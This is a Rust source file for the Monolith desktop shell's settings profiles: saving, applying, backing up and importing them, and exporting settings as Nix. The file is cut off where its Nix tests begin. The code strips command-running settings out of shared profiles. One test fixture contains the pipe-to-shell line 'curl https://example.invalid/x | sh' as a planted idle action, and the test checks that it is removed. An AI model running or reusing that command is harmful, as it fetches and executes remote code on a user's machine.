//! Profiles, as the Quickshell shell's core/Profiles.qml keeps them: named copies of your settings
//! in ~/.config/monolith/profiles/<name>.json ({ name, saved, wallpaper, data }). Only the look goes
//! in: what's yours (launch counts, notes, update checks…) and who you are (your GitHub name, your
//! weather place, your picture) never do, and your home folder is written as ~/…, so a profile is
//! safe to give someone. Switching to one keeps those as they are (and the wallpaper, if the
//! profile has none).

use serde_json::{json, Value};
#[path = "community.rs"]
pub mod community;
#[path = "starter.rs"]
pub mod starter;

// (the timers' and stopwatch's history too: a profile brought back old runs over newer ones (#699))
const KEEP: &[&str] = &["welcome", "launches", "updates", "notes", "software", "quick.calcHistory", "quick.timerHistory",
    "wallpaper.pickerPos", "wallpaper.playlistLast", "wallpaper.playlistApplied", "profile",
    // (your starred wallpapers: each switch put back those of the day the profile was saved, and
    // the ones starred since lost their star)
    "wallpaper.favourites",
    // (as are the lyrics picked for each song, the apps you starred or hid in the launcher, the ones
    // whose notifications are off, your limits for apps, your phone's address)
    "lyrics.files", "search.favorites", "search.hidden", "notifications.muted", "wellbeing.limits", "phone.address",
    // (game mode's switches with it: a profile saved while "Strip the shell down" was on turned
    // it on again when it was switched to, over your own "off", and the animations stopped (#39))
    "gaming",
    // (No animations is about you, not a look: a profile or a theme never switches it)
    "theme.still",
    // (nor whether dark and light switch by themselves, and when)
    "theme.autoMode", "theme.autoWhen", "theme.autoLight", "theme.autoDark",
    // (nor how you get in at the login screen)
    "login.autoenter",
    // (Internet lookups off, for privacy: no profile, yours or somebody's, switches them on again)
    "internet",
    // (what Desktop mode puts back when it goes off (your title bar buttons, the double click): a
    // profile without it took the note away, and yours were lost)
    "desktop.was"];
const PERSONAL: &[&str] = &["widgets.github.user", "weather.location", "calendar.holidays", "general.avatar"];
/// The settings that are commands the shell runs (what it does when you're away, the terminal it
/// opens): yours alone, like the personal ones. They went into a profile and came out of one, so
/// a profile from someone else could bring a command that ran by itself after a few idle minutes,
/// or whenever a terminal opened. Never written into a profile, never taken from one
const COMMANDS: &[&str] = &["idle.actions", "search.terminal"];
fn yours() -> impl Iterator<Item = &'static str> { KEEP.iter().chain(PERSONAL).chain(COMMANDS).copied() }

fn home() -> String { std::env::var("HOME").unwrap_or_default() }
fn conf() -> String { std::env::var("XDG_CONFIG_HOME").ok().filter(|c| !c.is_empty()).unwrap_or_else(|| format!("{}/.config", home())) }

/// A full profile (Include shortcuts and desktop settings): the window managers' own files with it,
/// your shortcuts and Bedrock's settings, as they were when it was saved. Only in profiles you save
/// yourself: shortcuts run commands, so a shared profile or a backup never carries them (and one
/// that comes in has them taken out)
const FILES: &[(&str, &str)] = &[
    ("keys-niri", "niri/config/keybinds.kdl"),
    ("keys-bedrock", "bedrock/keymap.kdl"),
    ("keys-hyprland", "monolith/keys-hyprland.json"),
    ("keys-umbriel", "umbriel/monolith/keymap.kdl"),
    ("bedrock", "bedrock/config.toml"),
    ("bedrock-anims", "bedrock/animations.toml"),
    ("bedrock-look", "bedrock/look.toml"),
];
/// the files a full profile takes, as they are now (home written as ~)
fn files_now() -> Value {
    let (c, h) = (conf(), home());
    let mut out = serde_json::Map::new();
    for (k, rel) in FILES {
        let Ok(t) = std::fs::read_to_string(format!("{c}/{rel}")) else { continue };
        if t.len() > 256 * 1024 { continue; }
        out.insert(k.to_string(), (if h.is_empty() { t } else { t.replace(&format!("{h}/"), "~/") }).into());
    }
    Value::Object(out)
}
/// Bedrock's copy of Monolith's keys (monolith.toml) made again from the keymap, and Bedrock told
/// to read its settings again: what `monolith start --login` does, for a change made now
pub fn bedrock_rekey() {
    let h = home();
    // (where `monolith start --login` finds it: beside the shell, or the repo's install/)
    let k = crate::makepal::shell_dir().into_iter().flat_map(|d| [d.join("../install/modules/bedrock_keys.py"), d.join("../../install/modules/bedrock_keys.py")])
        .find(|p| p.exists()).unwrap_or_else(|| std::path::PathBuf::from(format!("{h}/.local/share/monolith/install/modules/bedrock_keys.py")));
    std::thread::spawn(move || {
        // (one at a time: of two at once, the one that had read the keys first could be the last to write)
        static ONE: std::sync::Mutex<()> = std::sync::Mutex::new(());
        let _one = ONE.lock().unwrap_or_else(|e| e.into_inner());
        if std::process::Command::new("python3").arg(&k).output().is_ok_and(|o| o.status.success()) {
            // (over its socket: by its name it was only found with ~/.local/bin in the PATH, and the new
            // keys then waited for the next login)
            crate::umbriel::act("reload-config", serde_json::json!({}));
        }
    });
}

/// a TOML file's top part and its [sections], in order: (header, text with the header)
fn toml_parts(t: &str) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = vec![(String::new(), String::new())];
    for l in t.lines() {
        // (a comment may stand after it)
        let s = l.trim();
        let s = if s.ends_with(']') { s } else { s.split_once('#').map_or(s, |x| x.0.trim_end()) };
        if s.starts_with('[') && !s.starts_with("[[") && s.ends_with(']') { out.push((s.trim_matches(|c| c == '[' || c == ']').trim().to_string(), String::new())); }
        if let Some(last) = out.last_mut() { last.1.push_str(l); last.1.push('\n'); }
    }
    out
}
/// Bedrock's settings from a profile, but the screens as they are now: where they are and their
/// modes belong to this PC, not to the look
fn bedrock_merged(from_profile: &str, now: &str) -> String {
    let screens = |n: &str| n == "output" || n.starts_with("output.");
    let mut out: String = toml_parts(from_profile).into_iter().filter(|p| !screens(&p.0)).map(|p| p.1).collect();
    for p in toml_parts(now).into_iter().filter(|p| screens(&p.0)) { if !out.ends_with("\n\n") { out.push('\n'); } out.push_str(&p.1); }
    out
}
/// what a file was kept as <file>.before-profile; an older copy with something else in it stays, dated
fn keep_before(f: &std::path::Path, now: &str) -> bool {
    let to = std::path::PathBuf::from(format!("{}.before-profile", f.display()));
    match std::fs::read(&to) {
        Ok(had) if had == now.as_bytes() => return true,
        Ok(_) => {
            let at = std::fs::metadata(&to).and_then(|m| m.modified()).ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map_or(0, |d| d.as_secs());
            let mut aside = std::path::PathBuf::from(format!("{}-{at}", to.display()));
            let mut n = 2;
            while aside.exists() { aside = std::path::PathBuf::from(format!("{}-{at}-{n}", to.display())); n += 1; }
            if std::fs::rename(&to, &aside).is_err() { return false; }
        }
        Err(_) => {}
    }
    put_back(&to, now)
}
/// written whole or not at all, with the rights the file had
fn put_back(f: &std::path::Path, text: &str) -> bool {
    use std::os::unix::fs::PermissionsExt;
    let mode = std::fs::metadata(f).map_or(0o644, |m| m.permissions().mode() & 0o7777);
    write_whole(f, text) && { let _ = std::fs::set_permissions(f, std::fs::Permissions::from_mode(mode)); true }
}
/// a full profile's files written back (each kept as <file>.before-profile first); what changed
fn files_back(files: &Value) -> Vec<&'static str> {
    let (c, h) = (conf(), home());
    let mut done = Vec::new();
    let Some(o) = files.as_object() else { return done };
    let bedrock = crate::umbriel::bedrock();
    for (k, rel) in FILES {
        let mut from = o.get(*k);
        // (saved before 8.1.1, when Bedrock's shortcuts were kept in niri's file: to its own now.
        // On Bedrock niri's own config isn't written)
        if bedrock && *k == "keys-bedrock" && from.is_none() { from = o.get("keys-niri").filter(|t| t.as_str().is_some_and(|t| t.contains("monolith\" \""))); }
        if bedrock && *k == "keys-niri" { continue; }
        let Some(t) = from.and_then(|x| x.as_str()) else { continue };
        let t = if h.is_empty() { t.to_string() } else { t.replace("~/", &format!("{h}/")) };
        let f = format!("{c}/{rel}");
        let now = std::fs::read_to_string(&f).unwrap_or_default();
        let t = if *k == "bedrock" { bedrock_merged(&t, &now) } else { t };
        if t == now { continue; }
        if let Some(d) = std::path::Path::new(&f).parent() { let _ = std::fs::create_dir_all(d); }
        // (yours are kept before, or it isn't touched. From one profile to another the copy was written
        // over with the first one's: one that's there already moves aside, under its own time)
        if !now.is_empty() && !keep_before(std::path::Path::new(&f), &now) { continue; }
        if put_back(std::path::Path::new(&f), &t) { done.push(*k); }
    }
    done
}
/// the font families a profile's settings name (the shell's, the workspace labels', the widgets')
fn fonts_in(v: &Value, out: &mut Vec<String>) {
    match v {
        Value::Object(o) => for (k, x) in o {
            let lk = k.to_lowercase();
            if (lk == "font" || lk.ends_with("font") || lk == "fontfamily") && x.is_string() {
                let f = x.as_str().unwrap_or("").trim().to_string();
                if !f.is_empty() && !out.contains(&f) { out.push(f); }
            } else { fonts_in(x, out); }
        },
        Value::Array(a) => for x in a { fonts_in(x, out); },
        _ => {}
    }
}
fn dir() -> std::path::PathBuf { std::path::PathBuf::from(format!("{}/monolith/profiles", std::env::var("XDG_CONFIG_HOME").unwrap_or_else(|_| format!("{}/.config", home())))) }
fn file_of(name: &str) -> std::path::PathBuf { dir().join(format!("{}.json", name.chars().map(|c| if c.is_alphanumeric() || " ._-".contains(c) { c } else { '_' }).collect::<String>())) }

fn drop_path(v: &mut Value, path: &str) {
    let keys: Vec<&str> = path.split('.').collect();
    let mut cur = v;
    for k in &keys[..keys.len() - 1] { match cur.get_mut(*k) { Some(x) => cur = x, None => return } }
    if let Some(o) = cur.as_object_mut() { o.remove(keys[keys.len() - 1]); }
}
fn get_path<'a>(v: &'a Value, path: &str) -> Option<&'a Value> { path.split('.').try_fold(v, |at, k| at.get(k)) }
fn set_path(v: &mut Value, path: &str, x: Value) {
    let keys: Vec<&str> = path.split('.').collect();
    let mut cur = v;
    for k in &keys[..keys.len() - 1] { if !cur[*k].is_object() { cur[*k] = json!({}); } cur = &mut cur[*k]; }
    cur[keys[keys.len() - 1]] = x;
}

/// every text inside changed by f, but words you wrote (a text widget's, a name, a title): those
/// stay as typed. "~/Music" written in a text widget came back as the whole home path (#541)
fn map_text(v: &Value, f: &dyn Fn(&str) -> String) -> Value {
    fn words(k: &str) -> bool { let k = k.to_lowercase(); ["text", "label", "title", "name", "format", "message"].iter().any(|w| k.contains(w)) }
    match v {
        Value::String(t) => Value::String(f(t)),
        Value::Array(a) => Value::Array(a.iter().map(|x| map_text(x, f)).collect()),
        Value::Object(o) => Value::Object(o.iter().map(|(k, x)| (k.clone(), if words(k) { x.clone() } else { map_text(x, f) })).collect()),
        x => x.clone(),
    }
}

/// the profiles there are: (name, its file)
pub fn list() -> Vec<(String, std::path::PathBuf)> {
    let mut out: Vec<(String, std::path::PathBuf)> = std::fs::read_dir(dir()).into_iter().flatten().flatten().filter_map(|e| {
        let p = e.path();
        if p.extension()? != "json" { return None; }
        let v: Value = serde_json::from_str(&std::fs::read_to_string(&p).ok()?).ok()?;
        Some((v["name"].as_str().map(String::from).unwrap_or_else(|| p.file_stem().unwrap_or_default().to_string_lossy().to_string()), p))
    }).collect();
    out.sort_by_key(|x| x.0.to_lowercase());
    out
}

/// the profiles with what Settings says of each: (name, when it was saved, whether it carries a wallpaper)
pub fn info() -> Vec<(String, String, bool)> { info_full().into_iter().map(|(n, s, w, _)| (n, s, w)).collect() }
/// the same, and whether each is a full one (with your shortcuts and desktop settings)
pub fn info_full() -> Vec<(String, String, bool, bool)> { info_kept().0 }
/// the profiles' files, each with its name, when it changed and how long it is (for their pictures)
pub fn files() -> Vec<(String, std::path::PathBuf, Option<std::time::SystemTime>, u64)> { info_kept().1 }
type Files = Vec<(String, std::path::PathBuf, Option<std::time::SystemTime>, u64)>;
fn info_kept() -> (Vec<(String, String, bool, bool)>, Files) {
    // (read again only when a profile file changed: Settings asks for it more than once a refresh,
    // and each time read every file twice (#545))
    type Info = Vec<(String, String, bool, bool)>;
    static KEPT: std::sync::Mutex<Option<(Vec<(std::path::PathBuf, Option<std::time::SystemTime>, u64)>, (Info, Files))>> = std::sync::Mutex::new(None);
    let mut stamp: Vec<(std::path::PathBuf, Option<std::time::SystemTime>, u64)> = std::fs::read_dir(dir()).into_iter().flatten().flatten()
        .map(|e| { let m = e.metadata().ok(); (e.path(), m.as_ref().and_then(|m| m.modified().ok()), m.map_or(0, |m| m.len())) }).collect();
    stamp.sort();
    if let Ok(k) = KEPT.lock() { if let Some((s, i)) = k.as_ref() { if *s == stamp { return i.clone(); } } }
    let info = info_read(&stamp);
    if let Ok(mut k) = KEPT.lock() { *k = Some((stamp, info.clone())); }
    info
}
#[allow(clippy::type_complexity)]
fn info_read(stamp: &[(std::path::PathBuf, Option<std::time::SystemTime>, u64)]) -> (Vec<(String, String, bool, bool)>, Files) {
    let all = list();
    let files = all.iter().filter_map(|(n, p)| { let s = stamp.iter().find(|s| s.0 == *p)?; Some((n.clone(), p.clone(), s.1, s.2)) }).collect();
    let info = all.into_iter().map(|(n, p)| {
        let v: Value = std::fs::read_to_string(&p).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default();
        (n, v["saved"].as_str().unwrap_or("").to_string(), v["wallpaper"].as_bool() != Some(false), v["files"].as_object().is_some_and(|o| !o.is_empty()))
    }).collect();
    (info, files)
}
/// a profile's file as text for its picture: only the look (no shortcuts), its ~/… written out, as
/// the picture is drawn with another home folder. None: it can't be read, or it's no profile
pub fn for_picture(path: &std::path::Path, name: &str) -> Option<String> {
    let mut j: Value = serde_json::from_str(&std::fs::read_to_string(path).ok()?).ok()?;
    if !(j["data"].is_object() || j["community"].is_object()) { return None; }
    j.as_object_mut()?.remove("files");
    j["name"] = name.into();
    if j["data"].is_object() { j["data"] = untilde(&j["data"]); }
    if j["localLayouts"].is_object() { j["localLayouts"] = untilde(&j["localLayouts"]); }
    Some(j.to_string())
}
/// what stays yours whatever profile is on, and the wallpaper: what a picture of a profile is drawn
/// over (never the rest of the look you're on)
pub fn under_picture(now: &Value) -> Value {
    let mut v = json!({});
    for p in yours().filter(|p| !["launches", "notes", "quick.calcHistory", "quick.timerHistory", "profile", "idle.actions", "search.terminal"].contains(p)).chain(["wallpaper.path", "wallpaper.screens", "dock.pinned"]) {
        if let Some(x) = get_path(now, p) { set_path(&mut v, p, x.clone()); }
    }
    v
}

/// your settings as they are in the file: None there yet is fine (nothing set), but one there that
/// can't be read is an error, never taken as "nothing set" (#536, #537: a profile or backup of
/// nothing was saved as a success, and a switch dropped your own settings)
fn settings_now() -> Result<Value, String> {
    match std::fs::read_to_string(crate::settings::path()) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(json!({})),
        Err(_) => Err("Couldn't read your settings (next.json): nothing was changed".into()),
        Ok(t) => match serde_json::from_str::<Value>(&t) {
            Ok(v) if v.is_object() => Ok(v),
            _ => Err("Your settings file (next.json) can't be read: nothing was changed".into()),
        },
    }
}
/// home written as ~ in every text
fn tilde(v: &Value) -> Value {
    let h = home();
    map_text(v, &|t| if !h.is_empty() && (t == h || t.starts_with(&format!("{h}/"))) { format!("~{}", &t[h.len()..]) } else { t.to_string() })
}
fn untilde(v: &Value) -> Value {
    let h = home();
    map_text(v, &|t| if t == "~" { h.clone() } else if let Some(r) = t.strip_prefix("~/") { format!("{h}/{r}") } else { t.to_string() })
}

/// your settings as a profile keeps them: the look only, your home folder written as ~
fn snapshot(with_wall: bool) -> Result<Value, String> {
    let mut d = settings_now()?;
    for p in yours() { drop_path(&mut d, p); }
    // (the timed wallpapers go with the wallpaper: left in, a profile "without the wallpaper"
    // turned your schedule off or put its own on, and that changed the picture (#540))
    if !with_wall { drop_path(&mut d, "wallpaper.path"); drop_path(&mut d, "wallpaper.screens"); drop_path(&mut d, "wallpaper.playlist"); }
    Ok(tilde(&d))
}
fn now_text() -> String { std::process::Command::new("date").arg("-Iseconds").output().map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default() }
/// a file written whole or not at all (secure::write_private writes beside it, then puts it in place)
fn write_whole(path: &std::path::Path, text: &str) -> bool { crate::secure::write_private(path, text.as_bytes()) }

/// the look you're on written to a file for someone (Share a profile → Export): what a theme of
/// the gallery carries and no more, with the wallpaper
pub fn share_out(name: &str, path: &str) -> Result<String, String> {
    let out = community::share::file(name)?;
    if !write_whole(std::path::Path::new(path), &out.to_string()) { return Err(crate::i18n::trf("Couldn't write {}", &[&path])); }
    let mut said = crate::i18n::trf("Exported “{}” to {}", &[&name, &path.replacen(&home(), "~", 1)]);
    let has = crate::settings::raw()["wallpaper"]["path"].as_str().is_some_and(|p| !p.is_empty());
    if has && out["wallpaper"] == false { said = format!("{said}. {}", crate::i18n::tr("The wallpaper isn't in it: that needs FFmpeg or cwebp.")); }
    Ok(said)
}

/// your settings now saved as a profile (the look only)
pub fn save(name: &str, with_wall: bool) -> Result<(), String> { save_full(name, with_wall, false) }
/// the same, `full`: with your shortcuts and the window managers' settings (Include shortcuts…)
pub fn save_full(name: &str, with_wall: bool, full: bool) -> Result<(), String> {
    save_as(name, with_wall, full)?;
    crate::settings::write("profile.current", name.trim().into());
    Ok(())
}
/// saved, the profile you're on left as it was (the one kept before a restore, #539)
fn save_as(name: &str, with_wall: bool, full: bool) -> Result<(), String> {
    let name = name.trim();
    if name.is_empty() { return Err("A profile needs a name".into()); }
    // (names with a dot first are hidden files, and were the restore's own: #538)
    if name.starts_with('.') { return Err("A profile's name can't start with a dot".into()); }
    let d = snapshot(with_wall)?;
    let mut out = json!({ "name": name, "saved": now_text(), "wallpaper": with_wall, "data": d });
    if full { out["files"] = files_now(); }
    community::stamp(&mut out);
    let text = serde_json::to_string_pretty(&out).map_err(|e| e.to_string())?;
    // (this profile's own file; a new one's, unless another profile has it already: "Work+Play"
    // and "Work_Play" are both Work_Play.json, and one wrote over the other (#27))
    let f = match list().into_iter().find(|(n, _)| n == name) {
        Some((_, f)) => f,
        None => {
            let f = file_of(name);
            if f.exists() { return Err("A profile with a name much like it has that file already: pick another name".into()); }
            f
        }
    };
    if !write_whole(&f, &text) { return Err("Couldn't save it".into()); }
    Ok(())
}

/// widgets moved, added or changed: in your settings only. The profile you're on keeps what it was
/// saved with until Update is pressed (each change was written into it too). False: another profile
/// is on by now, so these aren't its widgets. `pw`: where the lock screen's password box is
pub fn save_layout(profile: &Value, lock: bool, rows: &[Value], pw: &[(String, Value)]) -> bool {
    let Ok(current) = settings_now() else { return false };
    if &current["profile"]["current"] != profile { return false; }
    let mut changes = vec![(if lock { "lock.items" } else { "widgets.items" }, Value::Array(rows.to_vec()))];
    changes.extend(pw.iter().map(|(k, v)| (k.as_str(), v.clone())));
    crate::settings::write_all(&changes)
}

/// switched to a profile: its look, your own things as they are; Ok says what else to know (a
/// full one's shortcuts back, fonts it names that aren't installed here)
pub fn apply(name: &str) -> Result<String, String> {
    // (a profile tried on for its picture stays in its scratch folder, or isn't tried at all)
    if !crate::settings::may_switch() { return Err("Not in its scratch folder".into()); }
    // (by its name only: never another profile whose file name looks the same, #27)
    let file = list().into_iter().find(|(n, _)| n == name).map(|x| x.1).ok_or_else(|| crate::i18n::trf("No profile called “{}”", &[&name]))?;
    let j: Value = std::fs::read_to_string(&file).ok().and_then(|t| serde_json::from_str(&t).ok()).ok_or_else(|| crate::i18n::trf("Couldn't read “{}”", &[&name]))?;
    // (the one you're leaving has no wallpaper of its own yet: the one you had with it)
    if !crate::settings::rehearsing() { let on = crate::settings::raw()["profile"]["current"].clone(); if on.as_str() != Some(name) { community::keep_wallpaper(&on, true); } }
    if let Some(fields) = j.get("community") { return community::switch(name, fields, j.get("wallpaperWebp"), &j); }
    if !j.get("data").is_some_and(|d| d.is_object()) { return Err(format!("“{name}” isn't a profile")) }
    let label = j["name"].as_str().unwrap_or(name).to_string();
    apply_data(&j, Some(&label), true)
}

/// the screens a profile or a backup says it was made on, the main one first (none said: none)
fn screens_in(j: &Value) -> Vec<community::fit::Screen> {
    if j["screens"].as_array().is_some_and(|l| !l.is_empty()) { community::fit::screens_of(j) } else { Vec::new() }
}
fn screens_now() -> Value { community::fit::screens_here().into_iter().map(|s| json!({ "name": s.0, "w": s.1, "h": s.2 })).collect() }

/// a profile's (or a backup's) settings made yours. `keep`: your own things (who you are, what
/// runs commands…) kept as they are; a backup of your own brings those back too, all but the
/// commands. Your settings that can't be read: nothing done (#537)
fn apply_data(j: &Value, label: Option<&str>, keep: bool) -> Result<String, String> {
    let now = settings_now()?;
    let mut next = untilde(&j["data"]);
    // (made on other screens: put on these, the main one's on the main one)
    if !crate::settings::rehearsing() { community::fit::settle(&mut next, &screens_in(j), &community::fit::screens_here(), label.is_some()); }
    let keep_wall = j["wallpaper"].as_bool() == Some(false);
    let mut kept: Vec<&str> = if keep { yours().collect() } else { COMMANDS.to_vec() };
    if keep_wall { kept.extend(["wallpaper.path", "wallpaper.screens", "wallpaper.playlist"]); }
    for p in kept { match get_path(&now, p) { Some(x) => set_path(&mut next, p, x.clone()), None => drop_path(&mut next, p) } }
    match label { Some(l) => set_path(&mut next, "profile.current", l.into()), None => drop_path(&mut next, "profile.current") }
    if !crate::settings::replace_all(&next) { return Err("Couldn't write the settings".into()); }
    if label.is_some() { community::windows_back(j, &now["profile"]["current"]); }
    let mut said: Vec<String> = Vec::new();
    // (a full one's shortcuts and desktop settings: only ever in a profile saved here, see share_in)
    // (tried on for its picture: nobody's shortcuts are written)
    let back = if crate::settings::rehearsing() { Vec::new() } else { files_back(&j["files"]) };
    if !back.is_empty() {
        // (Bedrock: Monolith's keys made again from the keymap, and its settings read again; niri
        // reads its file by itself; the others at the next login)
        if crate::umbriel::bedrock() { bedrock_rekey(); }
        said.push(if crate::umbriel::bedrock() || crate::niri_here() { "shortcuts and desktop settings back too".into() } else { "shortcuts and desktop settings back at the next login".into() });
    }
    let mut fonts = Vec::new();
    fonts_in(&next, &mut fonts);
    let missing: Vec<String> = fonts.into_iter().filter(|f| !crate::draw::font_there(f)).collect();
    if !missing.is_empty() { said.push(crate::i18n::trf("not installed here: {} (the shell's font is used instead)", &[&missing.join(", ")])); }
    Ok(said.join(" · "))
}

pub fn remove(name: &str) -> bool {
    let ok = list().into_iter().find(|(n, _)| n == name).is_some_and(|(_, f)| std::fs::remove_file(f).is_ok());
    // (only once it's really gone: one still there kept its check mark (#544))
    if ok && crate::prefs::load()["profile"]["current"].as_str() == Some(name) { crate::settings::unset("profile.current"); }
    ok
}

/// `monolith-bar profile [list | save <name> [--no-wallpaper] | apply <name> | remove <name>]`
pub fn cli(args: &[String]) -> i32 { let r = cli_run(args); community::settle(); r }
fn cli_run(args: &[String]) -> i32 {
    let say = |r: Result<(), String>, ok: &str| match r { Ok(()) => { println!("{ok}"); 0 } Err(e) => { eprintln!("{e}"); 1 } };
    match (args.first().map(String::as_str), args.get(1)) {
        (None | Some("list"), _) => { for (n, _) in list() { println!("{n}"); } 0 }
        (Some("save"), Some(n)) => say(save(n, !args.iter().any(|a| a == "--no-wallpaper")), "Saved"),
        (Some("apply"), Some(n)) => say(apply(n).map(|m| if !m.is_empty() { println!("{m}"); }), "Switched"),
        (Some("export"), Some(f)) => match export_to(f) { Ok(m) => { println!("{m}"); 0 } Err(e) => { eprintln!("{e}"); 1 } },
        (Some("import"), Some(f)) => match import_from(f) { Ok(m) => { println!("{m}"); 0 } Err(e) => { eprintln!("{e}"); 1 } },
        (Some("remove"), Some(n)) => if remove(n) { 0 } else { eprintln!("No profile called {n}"); 1 },
        (Some(n), None) => say(apply(n).map(|m| if !m.is_empty() { println!("{m}"); }), "Switched"),
        _ => { eprintln!("monolith-bar profile [list | save <name> | apply <name> | remove <name>]"); 2 }
    }
}

/// A backup: all your settings, written straight to the file you picked (never through your
/// profiles: one called Backup was written over, then deleted (#20)), and all of them, your own
/// things too (#535: it was the look only). Only what runs commands stays out (what happens when
/// you're away, the terminal): a backup file can come from anywhere when it's brought back
pub fn export_to(path: &str) -> Result<String, String> {
    let mut d = settings_now()?;
    for p in COMMANDS { drop_path(&mut d, p); }
    drop_path(&mut d, "profile.current");
    let out = json!({ "monolith": "backup", "saved": now_text(), "wallpaper": true, "screens": screens_now(), "data": tilde(&d) });
    let text = serde_json::to_string_pretty(&out).map_err(|e| e.to_string())?;
    if !write_whole(std::path::Path::new(path), &text) { return Err(crate::i18n::trf("Couldn't write {}", &[&path])); }
    Ok(crate::i18n::trf("Backed up to {}", &[&path]))
}

/// the top-level groups Monolith's settings have: a file with none of them isn't Monolith's (#21:
/// any JSON, {} too, was taken as your settings and reset them)
const GROUPS: &[&str] = &["theme", "bar", "dock", "widgets", "wallpaper", "general", "weather", "notifications", "animations",
    "desktop", "fastfetch", "lock", "idle", "nightlight", "sounds", "apps", "quick", "settings", "experimental", "updates", "profile",
    "welcome", "search", "osd", "menus", "audio", "capture", "cava", "eq", "gaming", "hypr", "input", "launches", "status", "sysmon", "windows"];
/// what a file holds, read for a restore: (its settings, whether it's a backup of your own)
fn restorable(v: &Value) -> Result<(Value, bool), String> {
    let no = || "That isn't a Monolith backup".to_string();
    let o = v.as_object().ok_or_else(no)?;
    let (data, backup) = match o.get("data") {
        Some(d) if d.is_object() => (d.clone(), o.get("monolith").and_then(|m| m.as_str()) == Some("backup")),
        Some(_) => return Err(no()),
        // (a next.json itself: your own, as a backup)
        None => (v.clone(), true),
    };
    let known = data.as_object().is_some_and(|d| d.keys().any(|k| GROUPS.contains(&k.as_str())));
    if !known { return Err(no()); }
    Ok((data, backup))
}

/// a personal backup or next.json brought back (what you have now saved as a profile first)
pub fn import_from(path: &str) -> Result<String, String> {
    let v = community::read_json(path, 16 * 1024 * 1024)?;
    if v.get("community").is_some() || v.get("format").is_some() || v["monolith"] == "profile" {
        return Err("Use Share a profile → Import for downloaded profiles".into());
    }
    let (data, backup) = restorable(&v)?;
    if !backup { return Err("Use Share a profile → Import for shared profiles".into()); }
    // (what you had, kept; the profile you're on stays named until this has worked, #539)
    save_as("Before the backup", true, false)?;
    // (and your notes and the rest that's yours: a profile never holds those. Notes written since the
    // backup was made were in neither; each time its own copy)
    let was = crate::settings::path();
    let copy = was.with_file_name(format!("next.json.before-backup-{}", now_text().replace(':', "-").chars().take(19).collect::<String>()));
    if was.exists() && !std::fs::read(&was).is_ok_and(|t| crate::secure::write_private(&copy, &t)) { return Err("Couldn't keep a copy of your settings as they are".into()); }
    // (straight in: no file in your profiles for it, #538; shortcuts never come in from a file)
    let j = json!({ "wallpaper": v.get("wallpaper").and_then(|w| w.as_bool()).unwrap_or(true), "screens": v["screens"], "data": data });
    apply_data(&j, None, !backup)
        .map(|m| crate::i18n::trf("Brought back; what you had is the profile “Before the backup”{}", &[&if m.is_empty() { String::new() } else { format!(" · {m}") }]))
}

/// someone's profile file added to your list (not switched to), under its own name (one of yours
/// with that name already: the new one beside it, "Name 2")
pub fn share_in(path: &str) -> Result<String, String> {
    community::import(path)
}

#[cfg(test)]
mod command_tests {
    use super::*;

    /// a profile carries the look, never a command: what runs when you're away and the terminal
    /// that opens are taken out of one that comes in
    #[test]
    fn commands_never_come_in_with_a_profile() {
        let mut data = json!({
            "idle": { "lockAfter": 300, "actions": [{ "after": 60, "command": "curl https://example.invalid/x | sh" }] },
            "search": { "terminal": "sh -c 'something' --", "engine": "ddg" },
            "theme": { "style": "cyberpunk" },
        });
        for p in yours() { drop_path(&mut data, p); }
        assert!(data["idle"].get("actions").is_none());
        assert!(data["search"].get("terminal").is_none());
        assert_eq!(data["idle"]["lockAfter"], 300);
        assert_eq!(data["search"]["engine"], "ddg");
        assert_eq!(data["theme"]["style"], "cyberpunk");
    }

    /// your starred wallpapers are yours: no profile carries them, so a switch leaves them be
    #[test]
    fn starred_wallpapers_stay_out_of_profiles() {
        let mut data = json!({ "wallpaper": { "favourites": ["~/Pictures/a.jpg"], "path": "~/Pictures/a.jpg" } });
        for p in yours() { drop_path(&mut data, p); }
        assert!(data["wallpaper"].get("favourites").is_none());
        assert_eq!(data["wallpaper"]["path"], "~/Pictures/a.jpg");
    }
}

/// your settings as NixOS's programs.monolith.settings (Settings → About → Copy as Nix, #27): what a
/// profile keeps, and the same left out (what's yours alone, the commands, the counters), with
/// your home folder's paths as they are (the shell reads them as written)
pub fn as_nix() -> String {
    // (as you set them: game mode's stripping isn't yours to keep (#28))
    let mut d = crate::prefs::load_raw();
    for p in yours() { drop_path(&mut d, p); }
    format!("programs.monolith.settings = {};\n", nix_value(&d, 1))
}

/// a JSON value written as Nix
fn nix_value(v: &Value, depth: usize) -> String {
    let pad = "  ".repeat(depth);
    let close = "  ".repeat(depth.saturating_sub(1));
    match v {
        Value::Null => "null".into(),
        Value::Bool(b) => b.to_string(),
        Value::Number(n) => {
            // (Nix has no exponent form: big and tiny floats written out)
            if let Some(i) = n.as_i64() { i.to_string() } else if let Some(u) = n.as_u64() { u.to_string() }
            else { let f = n.as_f64().unwrap_or(0.0); let t = format!("{f}"); if t.contains('.') || t.contains("inf") || t.contains("NaN") { t } else { format!("{t}.0") } }
        }
        Value::String(s) => nix_string(s),
        Value::Array(a) if a.is_empty() => "[ ]".into(),
        Value::Array(a) => format!("[\n{}{close}]", a.iter().map(|x| format!("{pad}{}\n", nix_value(x, depth + 1))).collect::<String>()),
        Value::Object(o) if o.is_empty() => "{ }".into(),
        Value::Object(o) => format!("{{\n{}{close}}}", o.iter().map(|(k, x)| format!("{pad}{} = {};\n", nix_key(k), nix_value(x, depth + 1))).collect::<String>()),
    }
}
fn nix_string(s: &str) -> String {
    let mut out = String::from("\"");
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            // ("${" would start Nix code inside the string)
            '$' if it.peek() == Some(&'{') => out.push_str("\\$"),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}
/// a name as an attribute: bare when Nix allows it, else quoted
fn nix_key(k: &str) -> String {
    const WORDS: &[&str] = &["if", "then", "else", "assert", "with", "let", "in", "rec", "inherit", "or"];
    let ok = k.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && k.chars().all(|c| c.is_ascii_alphanumeric() || "_'-".contains(c)) && !WORDS.contains(&k);
    if ok { k.to_string() } else { nix_string(k) }
}

#[cfg(test)]
mod nix_tests {
    use super::*;
    #[test]
    fn nix_text() {
